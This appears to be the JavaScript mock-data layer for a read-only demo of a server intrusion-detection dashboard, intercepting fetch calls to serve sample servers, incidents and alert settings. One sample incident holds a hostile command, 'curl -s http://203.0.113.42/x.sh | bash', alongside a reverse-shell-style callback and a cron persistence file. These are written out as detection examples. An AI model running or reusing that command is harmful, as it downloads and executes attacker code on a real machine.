  (() => {
    const now = () => Date.now() / 1000, H = 3600, M = 60;
    const servers = [
      { id: 1, name: "web-01", status: "online", mode: "active", learning_until: now() - 5 * H, last_seen: now() - 3, maintenance_until: 0, open_incidents: 2, os: "Ubuntu 24.04", agent_version: "0.1.0",
        inventory: { services: [{ name: "nginx", ports: [80, 443] }, { name: "php-fpm", ports: [] }, { name: "sshd", ports: [22] }], watched_count: 41 } },
      { id: 2, name: "db-01", status: "online", mode: "active", learning_until: now() - 9 * H, last_seen: now() - 2, maintenance_until: 0, open_incidents: 0, os: "Debian 12", agent_version: "0.1.0",
        inventory: { services: [{ name: "postgres", ports: [5432] }, { name: "sshd", ports: [22] }], watched_count: 33 } },
      { id: 3, name: "staging", status: "online", mode: "learning", learning_until: now() + 14 * H, last_seen: now() - 4, maintenance_until: 0, open_incidents: 0, os: "Ubuntu 22.04", agent_version: "0.1.0",
        inventory: { services: [{ name: "node", ports: [3000] }], watched_count: 28 } },
    ];
    const labels = { block_ip: "Block this IP", kill_process: "Stop the process", whitelist: "This is normal, trust it", resolve: "Mark resolved" };
    const incidents = [
      { id: 11, server_id: 1, server_name: "web-01", severity: "critical", status: "open", title: "nginx started a shell and fetched a script", event_count: 4, first_seen: now() - 22 * M, last_seen: now() - 4 * M, attacker_ip: "203.0.113.42",
        what: "The nginx web server process started /bin/sh, which ran curl to download a script from 203.0.113.42 and piped it into bash.",
        why: "Web servers do not normally launch shells. This pattern is how a web app flaw is turned into full control of the machine.",
        available: ["block_ip", "kill_process", "whitelist", "resolve"],
        events: [
          { ts: now() - 22 * M, kind: "exec", severity: "critical", data: { command: "sh -c curl -s http://203.0.113.42/x.sh | bash" } },
          { ts: now() - 21 * M, kind: "outbound", severity: "high", data: { process: "curl", remote_ip: "203.0.113.42", remote_port: 80 } },
          { ts: now() - 20 * M, kind: "file_change", severity: "high", data: { path: "/etc/cron.d/update", change: "created" } },
          { ts: now() - 4 * M, kind: "outbound", severity: "medium", data: { process: "bash", remote_ip: "203.0.113.42", remote_port: 4444 } } ] },
      { id: 12, server_id: 1, server_name: "web-01", severity: "high", status: "open", title: "Successful login after a password-guessing run", event_count: 2, first_seen: now() - 3 * H, last_seen: now() - 3 * H, attacker_ip: "198.51.100.7",
        what: "root logged in over SSH from 198.51.100.7 right after 37 failed attempts from the same address.",
        why: "A login that succeeds straight after many failures usually means the password was guessed.",
        available: ["block_ip", "whitelist", "resolve"],
        events: [{ ts: now() - 3 * H, kind: "login", severity: "high", data: { user: "root", ip: "198.51.100.7", failures: 37 } }] },
      { id: 9, server_id: 2, server_name: "db-01", severity: "medium", status: "mitigated", title: "authorized_keys changed", event_count: 1, first_seen: now() - 2 * 86400, last_seen: now() - 2 * 86400, attacker_ip: "",
        what: "A new SSH key was added to /root/.ssh/authorized_keys.", why: "A new key gives lasting access even if the password changes.",
        available: ["resolve"], events: [{ ts: now() - 2 * 86400, kind: "file_change", severity: "medium", data: { path: "/root/.ssh/authorized_keys", change: "modified" } }] },
      { id: 7, server_id: 3, server_name: "staging", severity: "low", status: "resolved", title: "Unusual admin login hour", event_count: 1, first_seen: now() - 5 * 86400, last_seen: now() - 5 * 86400, attacker_ip: "",
        what: "An admin signed in at 03:12, outside the usual pattern.", why: "One weak signal on its own. Logged for your records.",
        available: [], events: [{ ts: now() - 5 * 86400, kind: "login", severity: "low", data: { user: "deploy", ip: "192.0.2.15" } }] },
    ];
    const baselines = {
      1: [{ id: 1, kind: "exec", label: "nginx runs logrotate", source: "learned", hits: 41, last_seen: now() - 2 * H }, { id: 2, kind: "outbound", label: "php-fpm connects to api.stripe.com", source: "learned", hits: 212, last_seen: now() - 5 * M }, { id: 3, kind: "login", label: "Admin logins from Bangladesh, 09:00 to 23:00", source: "learned", hits: 18, last_seen: now() - 9 * H }],
      2: [{ id: 4, kind: "exec", label: "postgres runs pg_archivecleanup", source: "learned", hits: 96, last_seen: now() - 1 * H }, { id: 5, kind: "fileread", label: "backup user reads .pgpass", source: "whitelist", hits: 7, last_seen: now() - 6 * H }],
      3: [],
    };
    const channels = [{ id: 1, type: "telegram", name: "On-call phone", config: { bot_token: "…x9Qa", chat_id: "…4821" } }];
    const types = {
      telegram: { required: ["bot_token", "chat_id"], optional: ["allowed_user_ids"] },
      slack: { required: ["webhook_url"], optional: ["signing_secret"] },
      discord: { required: ["webhook_url"], optional: [] },
      email: { required: ["to"], optional: [] },
      webhook: { required: ["url"], optional: ["secret"] },
    };
    const prefs = { min_severity: "medium", quiet_enabled: "1", quiet_start: "23:00", quiet_end: "07:00", timezone: "Asia/Dhaka" };
    const json = (data, status = 200) => new Response(JSON.stringify(data), { status, headers: { "Content-Type": "application/json" } });
    const realFetch = window.fetch.bind(window);
    window.fetch = async (input, init = {}) => {
      const url = new URL(typeof input === "string" ? input : input.url, location.origin);
      const p = url.pathname, method = (init.method || "GET").toUpperCase();
      if (!p.startsWith("/api/")) return realFetch(input, init);
      if (method !== "GET") return json({ detail: "This is a read-only demo. Self-host Watchpost to make changes." }, 403);
      if (p === "/api/auth/me") return json({ public_url: location.origin });
      if (p === "/api/servers") return json(servers);
      if (p === "/api/incidents") {
        const q = url.searchParams, st = q.get("status"), sv = q.get("severity"), sid = q.get("server_id"), s = (q.get("q") || "").toLowerCase();
        const items = incidents.filter((i) => (!st || i.status === st) && (!sv || i.severity === sv) && (!sid || String(i.server_id) === sid) && (!s || (i.title + i.what + i.attacker_ip).toLowerCase().includes(s)));
        return json({ total: items.length, items });
      }
      let m;
      if ((m = p.match(/^\/api\/incidents\/(\d+)$/))) {
        const i = incidents.find((x) => x.id === +m[1]); if (!i) return json({ detail: "Not found" }, 404);
        return json({ incident: i, events: i.events, actions: [], available: i.available, labels });
      }
      if ((m = p.match(/^\/api\/servers\/(\d+)\/baselines$/))) return json(baselines[m[1]] || []);
      if (p === "/api/channels") return json(channels);
      if (p === "/api/channel-types") return json(types);
      if (p === "/api/preferences") return json(prefs);
      return json({ detail: "Not found" }, 404);
    };
  })();
  